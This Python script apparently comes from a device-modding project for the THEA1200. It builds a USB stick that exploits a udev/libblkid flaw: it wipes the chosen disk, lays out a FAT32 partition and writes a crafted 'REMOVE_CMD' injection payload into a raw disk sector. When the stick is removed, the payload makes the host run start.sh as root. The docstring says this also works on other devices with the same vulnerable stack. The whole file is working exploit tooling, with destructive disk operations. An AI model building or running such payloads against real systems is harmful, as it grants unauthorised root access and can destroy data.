#!/usr/bin/env python3
# License / attribution: free to use. If you use this tool, please credit
# "Entering FEL mode without opening the case" by jj-0:
# https://github.com/jj-0/fel_mode_from_linux
# Modifications or improvements should be reported back to jj-0 on GitHub:
# https://github.com/jj-0
"""Create a ready-to-use THE1200 USB stick.

This DESTROYS all data on the selected whole-disk USB device. It creates:

  * a new DOS/MBR partition table with one FAT32 partition (type 0x0c),
  * the FAT32 filesystem label (default: THE1200X), with start.sh and
    fel_mode copied into its root,
  * the ISW/udev REMOVE_CMD payload in the second-to-last 512-byte sector
    of the whole disk.

A 1 MiB gap is left at the start and at the end of the disk. The final
1 MiB is kept outside the partition so the ISW payload never overlaps
filesystem data; the payload itself is in sector N-2 (the last sector is
left untouched). The stick is ready for the default wait-fel flow:
unplug/reinsert it on a THEA1200, and start.sh is sourced from the stick.

WARNING: The crafted stick is a live root payload. On other devices with the
same vulnerable udev/libblkid stack, removal can execute REMOVE_CMD and then
start.sh as root. Only use it on hardware you own or are authorized to test.
"""
import argparse
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import build_usb_exploit as exploit

SECTOR_SIZE = 512
START_SECTOR = 2048
END_GAP_SECTORS = 2048


def die(msg):
    sys.exit("error: " + msg)


def run(cmd, **kwargs):
    print("+ " + " ".join(cmd))
    return subprocess.run(cmd, check=True, **kwargs)


def which_any(names):
    for name in names:
        path = shutil.which(name)
        if path:
            return path
    return None


def lsblk_tree(disk):
    raw = subprocess.check_output(
        [
            "lsblk",
            "-J",
            "-o",
            "NAME,TYPE,FSTYPE,LABEL,MOUNTPOINT,MOUNTPOINTS,SIZE",
            disk,
        ],
        text=True,
    )
    return json.loads(raw)["blockdevices"][0]


def walk_devices(dev):
    yield dev
    for child in dev.get("children", []) or []:
        yield from walk_devices(child)


def mounted_paths(disk):
    paths = []
    for d in walk_devices(lsblk_tree(disk)):
        if d.get("mountpoint"):
            paths.append(d["mountpoint"])
        for mp in d.get("mountpoints") or []:
            if mp and mp not in paths:
                paths.append(mp)
    return paths


def find_fel_mode(explicit):
    if explicit:
        p = Path(explicit).expanduser()
        if not p.is_file():
            die("fel_mode not found: %s" % p)
        return p

    here = Path(__file__).resolve().parent
    candidates = [
        here / "fel_mode",
        here / "prebuilt" / "fel_mode",
    ]
    candidates.extend(sorted(here.glob("dist/*/prebuilt/fel_mode")))
    candidates.extend(sorted(here.glob("dist/*/fel_mode")))
    for p in candidates:
        if p.is_file():
            return p
    die(
        "fel_mode not found next to this tool or in dist/*/prebuilt/; "
        "pass --fel-mode /path/to/fel_mode"
    )


def find_start_sh(explicit):
    if explicit:
        p = Path(explicit).expanduser()
    else:
        p = Path(__file__).resolve().parent / "start.sh"
    if not p.is_file():
        die("start.sh not found: %s (pass --start-sh /path/to/start.sh)" % p)
    return p


def build_payload(label):
    cmd = exploit.make_wait_fel_command(label)
    payload = exploit.MBR_SIG + b"\nE:REMOVE_CMD=" + cmd.encode() + b"\x00"
    if len(payload) > SECTOR_SIZE:
        die(
            "REMOVE_CMD payload too long for one sector (%d/%d bytes); "
            "use a shorter --label" % (len(payload), SECTOR_SIZE)
        )
    return cmd, payload


def main():
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument(
        "device",
        help="whole-disk USB device (e.g. /dev/sdX); DESTROYS all data on it",
    )
    ap.add_argument("--label", default=exploit.LABEL, help="FAT32 label (default: %s)" % exploit.LABEL)
    ap.add_argument("--yes", action="store_true", help="do not ask for confirmation")
    ap.add_argument("--dry-run", action="store_true", help="show what would be done; do not modify")
    ap.add_argument("--start-sh", help="start.sh to copy (default: next to this tool)")
    ap.add_argument("--fel-mode", help="fel_mode binary to copy (default: auto-detect)")
    args = ap.parse_args()

    if not re.match(r"^[A-Za-z0-9_-]{1,11}$", args.label):
        die("FAT32 label must be 1-11 characters from A-Z, a-z, 0-9, _ or -")

    if not args.dry_run and os.geteuid() != 0:
        die("must be run as root (use sudo) to partition, format and write the disk")

    target = args.device
    if not os.path.exists(target):
        die("target does not exist: %s" % target)
    st = os.stat(target)
    if not stat.S_ISBLK(st.st_mode):
        die("target is not a block device: %s" % target)

    disk = os.path.realpath(target)
    dev_type = subprocess.check_output(
        ["lsblk", "-dno", "TYPE", disk], text=True
    ).strip()
    if dev_type not in ("disk", "loop"):
        die("%s is a %s, not a whole disk; pass the whole-disk device (e.g. /dev/sdX)" % (disk, dev_type or "non-disk"))

    for tool in ("lsblk", "blockdev", "sfdisk", "mount", "umount"):
        if not shutil.which(tool):
            die("required host tool not found: %s" % tool)
    mkfs = which_any(("mkfs.vfat", "mkfs.fat"))
    if not mkfs:
        die("required host tool not found: mkfs.vfat")

    start_sh = find_start_sh(args.start_sh)
    fel_mode = find_fel_mode(args.fel_mode)

    total_size = int(subprocess.check_output(
        ["blockdev", "--getsize64", disk], text=True
    ).strip())
    sector_size = int(subprocess.check_output(
        ["blockdev", "--getss", disk], text=True
    ).strip())
    if sector_size != SECTOR_SIZE:
        die("%s has %d-byte logical sectors; this payload expects 512-byte sectors" % (disk, sector_size))

    sectors = total_size // SECTOR_SIZE
    part_start = START_SECTOR
    part_size = sectors - START_SECTOR - END_GAP_SECTORS
    part_end = part_start + part_size - 1
    if part_size < 65536:
        die(
            "%s is too small for a FAT32 partition with the required gaps "
            "(%d sectors available in partition)" % (disk, part_size)
        )

    cmd, payload = build_payload(args.label)
    mountpoints = mounted_paths(disk) if not args.dry_run else []

    print("device            : %s" % disk)
    print("size              : %d bytes (%d sectors of %d)" % (total_size, sectors, SECTOR_SIZE))
    print("partition table   : DOS/MBR, one FAT32 partition (type 0x0c)")
    print("partition         : sectors %d..%d (%d sectors, %.1f MiB)" % (
        part_start, part_end, part_size, part_size * SECTOR_SIZE / (1024 * 1024)))
    print("leading gap       : %d sectors (%.1f MiB)" % (part_start, part_start * SECTOR_SIZE / (1024 * 1024)))
    print("trailing gap      : %d sectors (%.1f MiB); ISW payload uses sector %d" % (
        END_GAP_SECTORS, END_GAP_SECTORS * SECTOR_SIZE / (1024 * 1024), sectors - 2))
    print("label             : %s" % args.label)
    print("files             : %s, %s" % (start_sh, fel_mode))
    print("REMOVE_CMD        : %d bytes (%d sector bytes with injection)" % (len(cmd), len(payload)))
    print("REMOVE_CMD mode   : wait-fel (default; sources %s/start.sh)" % args.label)
    print("WARNING           : this erases every partition and file on %s" % disk)
    if args.dry_run:
        print("dry run; not modifying anything")
        return

    if not args.yes:
        print("Type ERASE to permanently erase all data on %s:" % disk)
        if input("> ").strip() != "ERASE":
            die("aborted")

    if mountpoints:
        print("Unmounting existing partitions...")
        for mp in mountpoints:
            run(["umount", mp])
        time.sleep(0.5)
    if mounted_paths(disk):
        die("partitions on %s are still mounted; unmount them first" % disk)

    wipefs = shutil.which("wipefs")
    if wipefs:
        run([wipefs, "-a", disk])

    sfdisk_input = "label: dos\nunit: sectors\nstart=%d, size=%d, type=c\n" % (
        part_start, part_size)
    print("+ sfdisk --force -q %s" % disk)
    subprocess.run(
        ["sfdisk", "--force", "-q", disk],
        input=sfdisk_input,
        text=True,
        check=True,
    )

    partprobe = shutil.which("partprobe")
    if partprobe:
        run([partprobe, disk])
    else:
        run(["blockdev", "--rereadpt", disk])
    if shutil.which("udevadm"):
        subprocess.run(["udevadm", "settle"], check=False)

    part = disk + ("p1" if disk[-1].isdigit() else "1")
    deadline = time.time() + 10
    while not os.path.exists(part) and time.time() < deadline:
        time.sleep(0.2)
    if not os.path.exists(part):
        die("partition device %s did not appear" % part)

    run([mkfs, "-F", "32", "-n", args.label, part])

    mountpoint = tempfile.mkdtemp(prefix="the1200-setup-")
    mounted = False
    try:
        run(["mount", "-t", "vfat", "-o", "rw,uid=0,gid=0,umask=000", part, mountpoint])
        mounted = True
        for src in (start_sh, fel_mode):
            dst = os.path.join(mountpoint, src.name)
            print("copy %s -> %s" % (src, dst))
            shutil.copyfile(str(src), dst)
        os.sync()
        run(["umount", mountpoint])
        mounted = False
    finally:
        if mounted:
            subprocess.run(["umount", mountpoint], check=False)
        try:
            os.rmdir(mountpoint)
        except OSError:
            pass

    print("Writing ISW/REMOVE_CMD payload to sector %d..." % (sectors - 2))
    sec_off = (sectors - 2) * SECTOR_SIZE
    try:
        with open(disk, "r+b", buffering=0) as f:
            f.seek(sec_off)
            old = f.read(SECTOR_SIZE)
            if len(old) < SECTOR_SIZE:
                old += b"\x00" * (SECTOR_SIZE - len(old))
            sector = bytearray(old)
            sector[:len(payload)] = payload
            f.seek(sec_off)
            f.write(sector)
            f.flush()
            os.fsync(f.fileno())
    except PermissionError:
        die("permission denied writing %s (run with sudo/root)" % disk)

    print("Done. Ready to eject %s and test on THEA1200." % disk)
    print("Remember: the crafted stick is a live root payload; use only on authorized hardware.")


if __name__ == "__main__":
    main()
